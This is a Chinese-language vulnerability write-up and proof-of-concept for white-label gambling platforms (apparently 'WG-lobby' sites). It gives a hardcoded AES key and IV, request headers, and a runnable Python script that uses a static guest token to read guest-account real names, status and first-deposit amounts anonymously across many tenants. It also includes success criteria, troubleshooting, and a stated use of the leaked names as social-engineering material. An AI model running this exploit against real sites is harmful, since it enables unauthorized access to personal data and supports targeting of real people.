# WG-lobby 系白标盘 /hall/api/member/user/info 静态共享访客 token 匿名读 realName

## 结论（先说边界）
- 读侧：**零凭据**即可读取某租户共享访客账号上持久化的 `realName` / `userStatus` / `first_pay_amount`。
- 跨租户：同一个静态 `session_key` 在 491 个租户里，有 436 个映射到**不同**的访客账号（`account_type=1` Try）。也就是说 token 是全局共享的，但落到哪个访客账号由 siteCode 决定。
- 写侧：`withdrawAccountInfo` / `bindCrypto` / `offlineOrderV4` 同租户仍统一 `{"errorCode":41050,"msg":"试玩账号无权限，请联系客服！"}`。**拿不到资金动作**，本条只作为侦察/社工物料，不要当成提权链。

## 前置条件
1. 能直连该租户的 `api_domain`（或解析到同 IP 的落地域）；本机有系统代理时必须 `--noproxy '*'` 或 `requests(trust_env=False)`，否则代理页会造出假 200。
2. 知道目标租户的 `siteCode`，以及该租户启用的一种 `currency`（CNY/USDT/VND/INR/PKR/PHP/BRL/IDR/BDT/THB 之一）。
3. 无需 token、无需登录、无需设备态——静态 token 由匿名接口下发/固定。

## 信封格式（本路径是固定密钥，注意别用错）
- key = `46233ef7d5e864a0`（16B ASCII）
- IV  = `5421698523412578`（16B ASCII）
- AES-128-CBC + ZeroPadding，body = base64(ciphertext)
- 响应同样是 base64 密文，解出后去掉尾部 `\x00`。
- 与同产品其他接口常用的 `k1 = md5(token + md5hex(token))[2:18]` **不同**，这里不要派生。

## 复现脚本

```python
#!/usr/bin/env python3
# usage: python3 poc.py https://<api_domain> <siteCode> <currency>
import base64, json, sys
import requests
from Crypto.Cipher import AES

KEY = b"46233ef7d5e864a0"
IV  = b"5421698523412578"

def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    pad = (-len(raw)) % 16
    ct = AES.new(KEY, AES.MODE_CBC, IV).encrypt(raw + b"\x00" * pad)
    return base64.b64encode(ct).decode()

def dec(b64):
    ct = base64.b64decode(b64)
    pt = AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct)
    return pt.rstrip(b"\x00")

def call(base, site, cur, path):
    h = {
        "siteCode": str(site),
        "currency": str(cur),
        "x-data-mode": "chipher",
        "Content-Type": "text/plain",
    }
    r = requests.post(base.rstrip("/") + path, headers=h, data=enc({}),
                      verify=False, timeout=15, proxies={"http": None, "https": None})
    print(path, "HTTP", r.status_code)
    if r.status_code != 200:
        print(r.text[:300]); return None
    try:
        obj = json.loads(dec(r.text))
    except Exception as e:
        print("decrypt fail:", e, r.text[:120]); return None
    print(json.dumps(obj, ensure_ascii=False)[:500])
    # user/info 的 data 是二次 JSON 字符串
    if isinstance(obj.get("data"), str):
        try:
            obj["data"] = json.loads(obj["data"])
            print("data:", json.dumps(obj["data"], ensure_ascii=False))
        except Exception:
            pass
    return obj

if __name__ == "__main__":
    base, site, cur = sys.argv[1], sys.argv[2], sys.argv[3]
    # 1) 确认访客身份（account_type=1 Try，session_key 为全局静态 token）
    call(base, site, cur, "/hall/api/member/getFastLogin")
    # 2) 匿名读该租户访客账号资料
    call(base, site, cur, "/hall/api/member/user/info")
```

## 判据
- 第 1 步：`code=1`，`data.account_type=1`（Try）、`data.session_key` 为那个固定静态 token（非每次随机）。
- 第 2 步：`code=1`，解密后 `data` 是字符串形式的 JSON，含 `realName`、`userStatus`、`first_pay_amount`。
  - 实测样本：租户 126 → `realName=PROBECARD`；1275 → `ANONSWEEP`；510 → 探针写入的姓名、`userStatus=10`。
- 交叉验证：同一静态 token 对 491 个租户探测，436 个返回不同访客账号（说明资料是**按租户持久化**的，不是每次新建临时会话）。

## 为什么算漏洞 / 为什么只给 low
- 成立原因：`user/info` 只校验 `siteCode` 与信封，不校验真实会话；而访客身份由静态 token 直接给出，等于任何人都能读到该租户上一个访客留下的资料。
- 影响受限：写侧被 41050 挡住，无资金动作；读到的字段少（姓名/状态/首充额），所以定 low。用于识别"某租户是否被打过/被谁探过"、以及社工时的姓名线索。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 返回代理页 HTML / 假 200 | 走了系统代理，改 `--noproxy '*'` / `trust_env=False` |
| 解密乱码 / padding 报错 | 用了 `md5(token+md5(token))` 派生的 k1；本路径是固定 key |
| `code!=1` 或 41050 | currency 不是该租户启用的币种，或该租户已收紧试玩权限 |
| GET 返回 404 | 路由只收 POST，属正常对照 |
| 写侧 41050 | 预期行为——试玩账号无资金权限，不代表本条读侧不成立 |